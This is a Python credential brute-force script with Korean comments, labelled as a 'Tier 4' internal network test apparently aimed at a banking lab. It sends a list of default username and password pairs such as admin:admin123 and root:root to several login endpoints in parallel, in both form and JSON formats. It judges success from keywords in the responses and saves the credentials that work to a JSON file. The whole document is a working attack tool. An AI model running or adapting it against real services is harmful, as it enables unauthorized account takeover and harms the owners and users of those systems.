#!/usr/bin/env python3
"""
Enhanced Credential 스킬 v5.1 - 내부 네트워크 테스트
Tier 4 설정 적용: 송금 전용 MFA + 해시/MAX_CONTENT_LENGTH 완화
"""
import urllib.request
import urllib.error
import json
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
import time

# Tier 4 타겟 - 내부 네트워크
TARGETS = {
    'front': 'http://192.168.48.2:8000/login',
    'auth': 'http://192.168.32.3:8000/login',
    'host': 'http://127.0.0.1:19031/login',
}

CREDENTIALS = [
    ("admin", "admin123"), ("admin", "password"), ("admin", "admin"),
    ("customer", "customer123"), ("customer", "1234"), ("customer", "123456"),
    ("test", "test123"), ("user", "user123"),
    ("finlab", "finlab123"), ("finlab", "finlab"),
    ("root", "root"), ("guest", "guest"),
    ("bank", "bank123"), ("manager", "manager123"), ("operator", "operator123"),
]

def test_login(target_url, user, pwd):
    """Enhanced login test with multiple formats"""
    results = []
    
    # Try form-urlencoded (most common)
    try:
        data = f"user={user}&password={pwd}".encode()
        req = urllib.request.Request(target_url, data=data, method='POST')
        req.add_header('Content-Type', 'application/x-www-form-urlencoded')
        req.add_header('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
        req.add_header('Accept', 'text/html,application/xhtml+xml,application/json')
        
        start = time.time()
        with urllib.request.urlopen(req, timeout=5) as resp:
            elapsed = time.time() - start
            body = resp.read().decode('utf-8', errors='ignore').lower()
            
            # Enhanced success detection
            success_indicators = ['redirecting', 'dashboard', 'welcome', 'token', 'authenticated', 
                                 'session', 'user_id', 'account', 'success']
            success = any(ind in body for ind in success_indicators)
            
            results.append({
                'method': 'form',
                'status': resp.status,
                'elapsed': elapsed,
                'success': success,
                'body_preview': body[:100]
            })
    except urllib.error.HTTPError as e:
        body = e.read().decode('utf-8', errors='ignore').lower()
        success_indicators = ['redirecting', 'dashboard', 'welcome', 'token']
        success = any(ind in body for ind in success_indicators)
        results.append({
            'method': 'form',
            'status': e.code,
            'success': success,
            'error_body': body[:100]
        })
    except Exception as e:
        results.append({'method': 'form', 'error': str(e)[:50], 'success': False})
    
    # Try JSON format
    try:
        data = json.dumps({"user": user, "password": pwd}).encode()
        req = urllib.request.Request(target_url, data=data, method='POST')
        req.add_header('Content-Type', 'application/json')
        req.add_header('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')
        
        with urllib.request.urlopen(req, timeout=5) as resp:
            body = resp.read().decode('utf-8', errors='ignore').lower()
            success_indicators = ['token', 'authenticated', 'success', 'welcome']
            success = any(ind in body for ind in success_indicators)
            results.append({
                'method': 'json',
                'status': resp.status,
                'success': success
            })
    except urllib.error.HTTPError as e:
        results.append({'method': 'json', 'status': e.code, 'success': False})
    except:
        pass
    
    return results

def run_attack():
    print("="*70)
    print("Enhanced Credential 스킬 v5.1 - Tier 4 내부 네트워크 테스트")
    print("="*70)
    print(f"시간: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"타겟: {len(TARGETS)} 개 네트워크")
    print(f"Credential: {len(CREDENTIALS)} 개")
    print()
    
    all_results = []
    
    for network, target in TARGETS.items():
        print(f"\n{'='*70}")
        print(f"🎯 {network.upper()} 네트워크: {target}")
        print("="*70)
        
        network_results = []
        start_time = time.time()
        
        # Parallel testing
        with ThreadPoolExecutor(max_workers=20) as executor:
            futures = []
            for user, pwd in CREDENTIALS:
                future = executor.submit(test_login, target, user, pwd)
                futures.append((user, pwd, future))
            
            for user, pwd, future in futures:
                methods = future.result()
                for method_result in methods:
                    success = method_result.get('success', False)
                    status = method_result.get('status', 'ERR')
                    method = method_result.get('method', 'unknown')
                    
                    status_icon = "✅" if success else "❌"
                    print(f"  {status_icon} [{method:4s}] {user:12s}:{pwd:12s} - {status}")
                    
                    result = {
                        'network': network,
                        'target': target,
                        'username': user,
                        'password': pwd,
                        'method': method,
                        'status': status,
                        'success': success
                    }
                    network_results.append(result)
                    all_results.append(result)
        
        elapsed = time.time() - start_time
        successful = [r for r in network_results if r.get('success')]
        print(f"\n📊 {network} 결과: {len(successful)}/{len(network_results)} 성공 ({elapsed:.2f}s)")
    
    # Final summary
    print(f"\n{'='*70}")
    print("📈 종합 결과")
    print("="*70)
    
    total_success = [r for r in all_results if r.get('success')]
    by_network = {}
    for r in all_results:
        net = r['network']
        if net not in by_network:
            by_network[net] = {'total': 0, 'success': 0}
        by_network[net]['total'] += 1
        if r.get('success'):
            by_network[net]['success'] += 1
    
    for net, counts in by_network.items():
        print(f"  {net:10s}: {counts['success']:3d}/{counts['total']:3d} 성공")
    
    print(f"\n  총계      : {len(total_success):3d}/{len(all_results):3d} 성공")
    print("="*70)
    
    # Save results
    output = {
        'test_type': 'Enhanced Credential 스킬 v5.1 - Tier 4',
        'timestamp': datetime.now().isoformat(),
        'targets': TARGETS,
        'total_attempts': len(all_results),
        'successful': len(total_success),
        'by_network': {k: {'success': v['success'], 'total': v['total']} for k, v in by_network.items()},
        'results': all_results
    }
    
    with open('tier4_internal_test_results.json', 'w', encoding='utf-8') as f:
        json.dump(output, f, indent=2, ensure_ascii=False)
    
    print(f"\n💾 결과 저장: tier4_internal_test_results.json")
    return output

if __name__ == '__main__':
    run_attack()
